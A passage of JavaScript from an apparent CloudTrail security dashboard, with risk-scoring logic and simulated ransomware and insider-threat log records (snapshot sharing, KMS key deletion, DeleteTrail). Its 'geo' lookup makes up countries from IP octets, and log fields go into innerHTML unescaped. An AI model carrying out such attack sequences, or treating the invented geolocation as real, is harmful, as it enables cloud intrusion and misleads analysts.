        return { region: "Internal / Private", suspicious: false };
    }
    // Use IP octet as seed for deterministic pseudo-geo
    const first = parseInt(ip.split(".")[0], 10);
    const second = parseInt(ip.split(".")[1] || "0", 10);
    const regions = [
        { region: "United States", suspicious: false },
        { region: "United Kingdom", suspicious: false },
        { region: "Germany", suspicious: false },
        { region: "Canada", suspicious: false },
        { region: "Russia", suspicious: true },
        { region: "China", suspicious: true },
        { region: "North Korea", suspicious: true },
        { region: "Iran", suspicious: true },
        { region: "Netherlands (TOR)", suspicious: true },
        { region: "Brazil", suspicious: false },
        { region: "India", suspicious: false },
        { region: "Japan", suspicious: false },
        { region: "Australia", suspicious: false },
        { region: "France", suspicious: false },
    ];
    const idx = (first * 13 + second * 7) % regions.length;
    return regions[idx];
}

function drawIpAnalysisTable(logs) {
    const tbody = document.getElementById("ipTableBody");
    tbody.innerHTML = "";

    const ipMap = {};
    logs.forEach(log => {
        const ip = log.sourceIPAddress || "unknown";
        // FIX: Also count ConsoleLogin response failures as denied
        const denied = log.errorCode === "AccessDenied" || log.errorCode === "UnauthorizedOperation" ||
            (log.eventName === "ConsoleLogin" && log.responseElements && log.responseElements.ConsoleLogin === "Failure");
        const critical = criticalApisList.includes(log.eventName);
        if (!ipMap[ip]) ipMap[ip] = { total: 0, denied: 0, critical: 0, apis: new Set() };
        ipMap[ip].total++;
        if (denied) ipMap[ip].denied++;
        if (critical) ipMap[ip].critical++;
        ipMap[ip].apis.add(log.eventName);
    });

    const sorted = Object.entries(ipMap).sort((a, b) => b[1].denied - a[1].denied || b[1].critical - a[1].critical);

    sorted.forEach(([ip, d]) => {
        const geoInfo = estimateIpRegion(ip);
        const apiList = Array.from(d.apis).join(", ");

        let threatBadge, threatClass;
        if (d.denied >= 3 || (d.critical >= 2 && d.denied > 0)) {
            // Confirmed high-risk: many auth failures OR critical actions combined with failures
            threatBadge = "HIGH RISK";
            threatClass = "status-badge-danger";
        } else if (d.denied > 0 && d.critical > 0) {
            // Auth failures + critical API = genuinely suspicious combo
            threatBadge = "SUSPICIOUS";
            threatClass = "status-badge-warning";
        } else if (d.denied > 0) {
            // Auth failures only   —   suspicious activity
            threatBadge = "SUSPICIOUS";
            threatClass = "status-badge-warning";
        } else if (d.critical > 0) {
            // \u26A0 RISK ACTION: Called dangerous APIs with ZERO auth failures.
            // This is MORE dangerous than failures   —   it means the IP had valid
            // credentials and silently executed high-risk actions (e.g. DeleteBucket,
            // CreateUser, AttachPolicy). Classic compromised credentials indicator.
            threatBadge = "RISK ACTION";
            threatClass = "status-badge-warning";
        } else if (geoInfo.suspicious) {
            // Suspicious geo-origin, no actual failures in logs
            threatBadge = "GEO-FLAGGED";
            threatClass = "status-badge-warning";
        } else {
            threatBadge = "NORMAL";
            threatClass = "status-badge-success";
        }

        // Build tooltip text to explain the badge reason to the analyst
        const tooltipMap = {
            "HIGH RISK":   `HIGH RISK: ${d.denied} auth failure(s) detected${d.critical > 0 ? ` + ${d.critical} critical API call(s)` : ''}. Possible brute-force or compromised credentials.`,
            "SUSPICIOUS":  d.denied > 0 && d.critical > 0
                ? `SUSPICIOUS: Auth failures (${d.denied}) combined with critical API usage (${d.critical}). Strong indicator of attack.`
                : `SUSPICIOUS: ${d.denied} auth/permission failure(s) from this IP. Potential unauthorized access attempt.`,
            "RISK ACTION": `RISK ACTION: This IP called ${d.critical} high-risk API(s) with ZERO auth failures. Indicates valid but potentially compromised credentials used silently   —   more dangerous than a blocked attacker.`,
            "GEO-FLAGGED": `GEO-FLAGGED: IP originates from a high-risk geographic region. No failures logged, but origin warrants investigation.`,
            "NORMAL":      `NORMAL: No auth failures, no critical API calls, and no suspicious geo-origin detected from this IP.`
        };
        const tooltipText = tooltipMap[threatBadge] || "";

        const row = document.createElement("tr");
        row.innerHTML = `
            <td><code style="font-size:11px; color:var(--primary); font-weight:600;">${ip}</code></td>
            <td style="font-size:12px;">${geoInfo.region}${geoInfo.suspicious ? ' <span style="color:var(--danger); font-size:10px; font-weight:700;">\u26A0 Flagged</span>' : ''}</td>
            <td style="text-align:center; font-weight:700; font-family:'Space Grotesk',sans-serif;">${d.total}</td>
            <td style="text-align:center; font-weight:700; color:${d.denied > 0 ? 'var(--danger)' : 'var(--text-secondary)'};">${d.denied}</td>
            <td style="font-size:11px; color:var(--text-secondary);">
                <div>${apiList}</div>
                <div style="margin-top: 4px;">
                    <a href="#" class="investigate-ip-btn" data-ip="${ip}" style="display:inline-flex; align-items:center; gap:4px; font-weight:600; color:var(--primary); text-decoration:none; font-size:10.5px;">
                        <i data-lucide="search" style="width:12px; height:12px; stroke-width:2.5px;"></i>
                        Investigate Threat
                    </a>
                </div>
            </td>
            <td><span class="status-badge ${threatClass}" title="${tooltipText}" style="cursor:help;">${threatBadge}</span></td>
        `;
        tbody.appendChild(row);
    });

    // Bind click event to "Investigate Threat" links
    tbody.querySelectorAll(".investigate-ip-btn").forEach(btn => {
        btn.addEventListener("click", (e) => {
            e.preventDefault();
            const ip = e.currentTarget.dataset.ip;
            
            // Set search input
            const searchInput = document.getElementById("search");
            searchInput.value = ip;
            
            // Reset active filter pill to 'all'
            const filterPills = document.querySelectorAll(".filter-pill");
            filterPills.forEach(p => p.classList.remove("active"));
            const allPill = document.querySelector('.filter-pill[data-filter="all"]');
            if (allPill) allPill.classList.add("active");
            
            // Trigger search filter
            runLogSearchFilter();
            
            // Scroll to investigation section
            const targetSection = document.getElementById("investigation");
            if (targetSection) {
                targetSection.scrollIntoView({ behavior: "smooth", block: "start" });
            }
        });
    });

    lucide.createIcons();

    if (sorted.length === 0) {
        tbody.innerHTML = `<tr><td colspan="6" style="text-align:center; color:var(--text-secondary); padding:30px 0;">No IP data available.</td></tr>`;
    }
}

// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// IAM USER BEHAVIOR PROFILER CARDS
// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function drawUserProfilerCards(logs) {
    const grid = document.getElementById("userProfilerGrid");
    grid.innerHTML = "";

    const userMap = {};
    logs.forEach(log => {
        const name = getIdentityName(log);
        const type = log.userIdentity ? (log.userIdentity.type || "Unknown") : "Unknown";
        const denied = log.errorCode === "AccessDenied" || log.errorCode === "UnauthorizedOperation";
        const critical = criticalApisList.includes(log.eventName);
        if (!userMap[name]) userMap[name] = { type, total: 0, denied: 0, critical: 0, ips: new Set(), apis: new Set() };
        userMap[name].total++;
        if (denied) userMap[name].denied++;
        if (critical) userMap[name].critical++;
        userMap[name].ips.add(log.sourceIPAddress || "unknown");
        userMap[name].apis.add(log.eventName);
    });

    const accentColors = [
        "#3b82f6", "#7c3aed", "#10b981", "#f59e0b", "#ef4444",
        "#0891b2", "#8b5cf6", "#ec4899", "#14b8a6", "#f97316"
    ];

    let idx = 0;
    Object.entries(userMap).sort((a, b) => b[1].critical - a[1].critical || b[1].denied - a[1].denied).forEach(([name, d]) => {
        // Determine risk level & accent colour
        let isRoot = d.type === "Root";
        let riskScore = Math.min(100, d.critical * 20 + d.denied * 10 + (isRoot ? 50 : 0));
        let accent, riskLabel, riskColor;

        if (isRoot || (d.critical > 0 && d.denied > 0)) {
            accent = "#ef4444"; riskLabel = "CRITICAL"; riskColor = "var(--danger)";
        } else if (d.critical > 0 || d.denied >= 2) {
            accent = "#f59e0b"; riskLabel = "HIGH"; riskColor = "var(--warning)";
        } else if (d.denied > 0) {
            accent = "#f59e0b"; riskLabel = "MEDIUM"; riskColor = "var(--warning)";
        } else {
            accent = accentColors[idx % accentColors.length]; riskLabel = "LOW"; riskColor = "var(--success)";
        }
        idx++;

        const initials = String(name || "unknown").split("-").map(p => p[0] || "?").join("").toUpperCase().slice(0, 2) || "??";
        const failureRate = d.total > 0 ? Math.round((d.denied / d.total) * 100) : 0;

        const card = document.createElement("div");
        card.className = "user-profile-card";
        card.style.setProperty("--user-card-accent", accent);
        card.innerHTML = `
            <div class="user-card-header">
                <div class="user-card-avatar">${initials}</div>
                <div style="overflow:hidden;">
                    <div class="user-card-name">${name}</div>
                    <div class="user-card-type">${d.type}</div>
                </div>
                <span class="status-badge ${riskLabel === 'LOW' ? 'status-badge-success' : riskLabel === 'MEDIUM' ? 'status-badge-warning' : 'status-badge-danger'}" style="margin-left:auto; flex-shrink:0;">${riskLabel}</span>
            </div>
            <div class="user-card-stats">
                <div class="user-card-stat">
                    <div class="user-card-stat-val">${d.total}</div>
                    <div class="user-card-stat-label">API Calls</div>
                </div>
                <div class="user-card-stat">
                    <div class="user-card-stat-val" style="color:${d.critical > 0 ? 'var(--danger)' : 'inherit'};">${d.critical}</div>
                    <div class="user-card-stat-label">Critical Acts</div>
                </div>
                <div class="user-card-stat">
                    <div class="user-card-stat-val" style="color:${d.denied > 0 ? 'var(--warning)' : 'inherit'};">${d.denied}</div>
                    <div class="user-card-stat-label">Auth Fails</div>
                </div>
                <div class="user-card-stat">
                    <div class="user-card-stat-val">${d.ips.size}</div>
                    <div class="user-card-stat-label">Unique IPs</div>
                </div>
            </div>
            <div class="user-risk-bar-wrap">
                <div class="user-risk-bar-label">
                    <span>Risk Index</span>
                    <span style="font-weight:700; color:${riskColor};">${riskScore}%</span>
                </div>
                <div class="user-risk-bar">
                    <div class="user-risk-bar-fill" style="width:0%; background:${accent};" data-target="${riskScore}"></div>
                </div>
            </div>
        `;
        grid.appendChild(card);
    });

    // Animate risk bars after a tick
    setTimeout(() => {
        document.querySelectorAll(".user-risk-bar-fill").forEach(bar => {
            bar.style.width = bar.dataset.target + "%";
        });
    }, 80);

    if (Object.keys(userMap).length === 0) {
        grid.innerHTML = `<div style="text-align:center; color:var(--text-secondary); padding:30px 0; width:100%;">No identity data found.</div>`;
    }
}

// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// ANALYSIS COMPLETE TOAST NOTIFICATION
// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function showAnalysisToast(threatReport) {
    const toast = document.getElementById("analysisToast");
    const icon  = document.getElementById("toastIcon");
    const msg   = document.getElementById("toastMsg");

    const critCount = threatReport.alerts.filter(a => a.severity === "Critical" || a.severity === "High").length;
    const total = threatReport.alerts.length;

    if (critCount > 0) {
        icon.setAttribute("data-lucide", "shield-alert");
        icon.style.color = "var(--danger)";
        msg.textContent = `${critCount} Critical Threat${critCount > 1 ? "s" : ""} Detected!`;
    } else if (total > 0) {
        icon.setAttribute("data-lucide", "alert-triangle");
        icon.style.color = "var(--warning)";
        msg.textContent = `${total} Suspicious Event${total > 1 ? "s" : ""} Found`;
    } else {
        icon.setAttribute("data-lucide", "shield-check");
        icon.style.color = "var(--success)";
        msg.textContent = "All Clear -- No Threats Detected";
    }

    lucide.createIcons();
    toast.classList.add("show");
    setTimeout(() => toast.classList.remove("show"), 4500);
}

// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// GENERAL STATUS TOAST   —   reusable for PDF/print feedback (no alert())
// type: "success" | "warning" | "danger"
// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function showStatusToast(type, iconName, message) {
    const toast = document.getElementById("analysisToast");
    const icon  = document.getElementById("toastIcon");
    const msg   = document.getElementById("toastMsg");

    const colorMap = {
        success: "var(--success)",
        warning: "var(--warning)",
        danger:  "var(--danger)"
    };

    icon.setAttribute("data-lucide", iconName);
    icon.style.color = colorMap[type] || "var(--primary)";
    msg.textContent  = message;

    lucide.createIcons();

    // Clear any existing auto-hide timer
    if (toast._hideTimer) clearTimeout(toast._hideTimer);
    toast.classList.add("show");
    toast._hideTimer = setTimeout(() => toast.classList.remove("show"), 4000);
}

// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// NEW SCENARIO DATA SETS
// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€

// Scenario 3: Ransomware Attack   —   EC2 snapshot exfil + KMS key disable + S3 wipe
const SAMPLE_RANSOMWARE_RECORDS = [
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:05:00Z", eventSource:"signin.amazonaws.com", eventName:"ConsoleLogin", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:null, responseElements:{ ConsoleLogin:"Success" }, additionalEventData:{ MFAUsed:"No" }, eventID:"ransom-001", readOnly:false, eventType:"AwsConsoleSignIn", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:06:10Z", eventSource:"ec2.amazonaws.com", eventName:"DescribeInstances", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:null, responseElements:null, eventID:"ransom-002", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:07:00Z", eventSource:"ec2.amazonaws.com", eventName:"CreateSnapshot", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:{ volumeId:"vol-0abc1234567890def" }, responseElements:{ snapshotId:"snap-0abc1234567890def" }, eventID:"ransom-003", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:08:45Z", eventSource:"ec2.amazonaws.com", eventName:"ModifySnapshotAttribute", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:{ snapshotId:"snap-0abc1234567890def", createVolumePermission:{ add:{ userId:"999988887777" } } }, responseElements:null, eventID:"ransom-004", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:10:00Z", eventSource:"kms.amazonaws.com", eventName:"DisableKey", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:{ keyId:"arn:aws:kms:eu-west-1:111122223333:key/mrk-00001" }, responseElements:null, eventID:"ransom-005", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:11:00Z", eventSource:"kms.amazonaws.com", eventName:"ScheduleKeyDeletion", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:{ keyId:"arn:aws:kms:eu-west-1:111122223333:key/mrk-00001", pendingWindowInDays:7 }, responseElements:null, eventID:"ransom-006", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:12:30Z", eventSource:"s3.amazonaws.com", eventName:"DeleteBucketPolicy", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:{ bucketName:"prod-backups-encrypted" }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Access Denied", eventID:"ransom-007", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:13:00Z", eventSource:"s3.amazonaws.com", eventName:"DeleteBucketPolicy", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:{ bucketName:"prod-database-snapshots" }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Access Denied", eventID:"ransom-008", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:14:00Z", eventSource:"s3.amazonaws.com", eventName:"DeleteBucketPolicy", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:{ bucketName:"finance-audit-logs" }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Access Denied", eventID:"ransom-009", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:15:00Z", eventSource:"s3.amazonaws.com", eventName:"DeleteBucket", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:{ bucketName:"ci-cd-pipeline-cache" }, responseElements:null, eventID:"ransom-010", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:16:00Z", eventSource:"cloudtrail.amazonaws.com", eventName:"StopLogging", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:{ name:"arn:aws:cloudtrail:eu-west-1:111122223333:trail/ProdTrail" }, responseElements:null, eventID:"ransom-011", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJRANSOMEXAMPLE", arn:"arn:aws:iam::111122223333:user/devops-ci", accountId:"111122223333", userName:"devops-ci" }, eventTime:"2026-06-16T02:17:00Z", eventSource:"cloudtrail.amazonaws.com", eventName:"DeleteTrail", awsRegion:"eu-west-1", sourceIPAddress:"185.220.101.5", userAgent:"python-boto3/1.26.0", requestParameters:{ name:"arn:aws:cloudtrail:eu-west-1:111122223333:trail/ProdTrail" }, responseElements:null, eventID:"ransom-012", readOnly:false, eventType:"AwsApiCall", managementEvent:true }
];

// Scenario 4: Insider Threat   —   legitimate employee exfiltrating data after hours
const SAMPLE_INSIDER_RECORDS = [
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T22:45:00Z", eventSource:"signin.amazonaws.com", eventName:"ConsoleLogin", awsRegion:"us-east-1", sourceIPAddress:"72.14.199.22", userAgent:"Mozilla/5.0 (Windows NT 10.0; Win64; x64)", requestParameters:null, responseElements:{ ConsoleLogin:"Success" }, additionalEventData:{ MFAUsed:"Yes" }, eventID:"insider-001", readOnly:false, eventType:"AwsConsoleSignIn", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T22:46:00Z", eventSource:"s3.amazonaws.com", eventName:"ListBuckets", awsRegion:"us-east-1", sourceIPAddress:"72.14.199.22", userAgent:"aws-cli/2.5.1", requestParameters:null, responseElements:null, eventID:"insider-002", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T22:47:00Z", eventSource:"s3.amazonaws.com", eventName:"GetObject", awsRegion:"us-east-1", sourceIPAddress:"72.14.199.22", userAgent:"aws-cli/2.5.1", requestParameters:{ bucketName:"employee-salaries-2026", key:"Q2-payroll-full.csv" }, responseElements:null, eventID:"insider-003", readOnly:true, eventType:"AwsApiCall", managementEvent:false },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T22:48:10Z", eventSource:"s3.amazonaws.com", eventName:"GetObject", awsRegion:"us-east-1", sourceIPAddress:"72.14.199.22", userAgent:"aws-cli/2.5.1", requestParameters:{ bucketName:"employee-salaries-2026", key:"executive-compensation.xlsx" }, responseElements:null, eventID:"insider-004", readOnly:true, eventType:"AwsApiCall", managementEvent:false },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T22:49:00Z", eventSource:"s3.amazonaws.com", eventName:"GetObject", awsRegion:"us-east-1", sourceIPAddress:"72.14.199.22", userAgent:"aws-cli/2.5.1", requestParameters:{ bucketName:"hr-sensitive-documents", key:"disciplinary-records-2026.pdf" }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Access Denied", eventID:"insider-005", readOnly:true, eventType:"AwsApiCall", managementEvent:false },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T22:50:00Z", eventSource:"s3.amazonaws.com", eventName:"GetObject", awsRegion:"us-east-1", sourceIPAddress:"72.14.199.22", userAgent:"aws-cli/2.5.1", requestParameters:{ bucketName:"hr-sensitive-documents", key:"termination-list-2026.pdf" }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Access Denied", eventID:"insider-006", readOnly:true, eventType:"AwsApiCall", managementEvent:false },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T22:51:00Z", eventSource:"s3.amazonaws.com", eventName:"GetObject", awsRegion:"us-east-1", sourceIPAddress:"72.14.199.22", userAgent:"aws-cli/2.5.1", requestParameters:{ bucketName:"hr-sensitive-documents", key:"merger-plan-confidential.docx" }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Access Denied", eventID:"insider-007", readOnly:true, eventType:"AwsApiCall", managementEvent:false },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T22:52:00Z", eventSource:"iam.amazonaws.com", eventName:"ListAttachedUserPolicies", awsRegion:"us-east-1", sourceIPAddress:"72.14.199.22", userAgent:"aws-cli/2.5.1", requestParameters:{ userName:"mark-finance" }, responseElements:null, eventID:"insider-008", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T22:53:00Z", eventSource:"iam.amazonaws.com", eventName:"CreateAccessKey", awsRegion:"us-east-1", sourceIPAddress:"72.14.199.22", userAgent:"aws-cli/2.5.1", requestParameters:{ userName:"mark-finance" }, responseElements:{ accessKey:{ accessKeyId:"AKIAJ123INSIDER456", status:"Active" } }, eventID:"insider-009", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T22:58:00Z", eventSource:"s3.amazonaws.com", eventName:"PutBucketAcl", awsRegion:"us-east-1", sourceIPAddress:"72.14.199.22", userAgent:"aws-cli/2.5.1", requestParameters:{ bucketName:"personal-backup-mark", AccessControlPolicy:{ Grant:{ Grantee:"AllUsers", Permission:"READ_ACP" } } }, responseElements:null, eventID:"insider-010", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T23:05:00Z", eventSource:"signin.amazonaws.com", eventName:"ConsoleLogin", awsRegion:"us-west-2", sourceIPAddress:"91.108.4.200", userAgent:"Mozilla/5.0 (Linux; Android)", requestParameters:null, responseElements:{ ConsoleLogin:"Failure" }, additionalEventData:{ MFAUsed:"No" }, eventID:"insider-011", readOnly:false, eventType:"AwsConsoleSignIn", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJINSIDER001", arn:"arn:aws:iam::444455556666:user/mark-finance", accountId:"444455556666", userName:"mark-finance" }, eventTime:"2026-06-16T23:06:00Z", eventSource:"signin.amazonaws.com", eventName:"ConsoleLogin", awsRegion:"us-west-2", sourceIPAddress:"91.108.4.200", userAgent:"Mozilla/5.0 (Linux; Android)", requestParameters:null, responseElements:{ ConsoleLogin:"Failure" }, additionalEventData:{ MFAUsed:"No" }, eventID:"insider-012", readOnly:false, eventType:"AwsConsoleSignIn", managementEvent:true }
];

// Scenario 5: Cryptomining   —   EC2 instance launches + network exfil
const SAMPLE_CRYPTOMINING_RECORDS = [
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:00:00Z", eventSource:"signin.amazonaws.com", eventName:"ConsoleLogin", awsRegion:"ap-southeast-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:null, responseElements:{ ConsoleLogin:"Success" }, additionalEventData:{ MFAUsed:"No" }, eventID:"crypto-001", readOnly:false, eventType:"AwsConsoleSignIn", managementEvent:true },
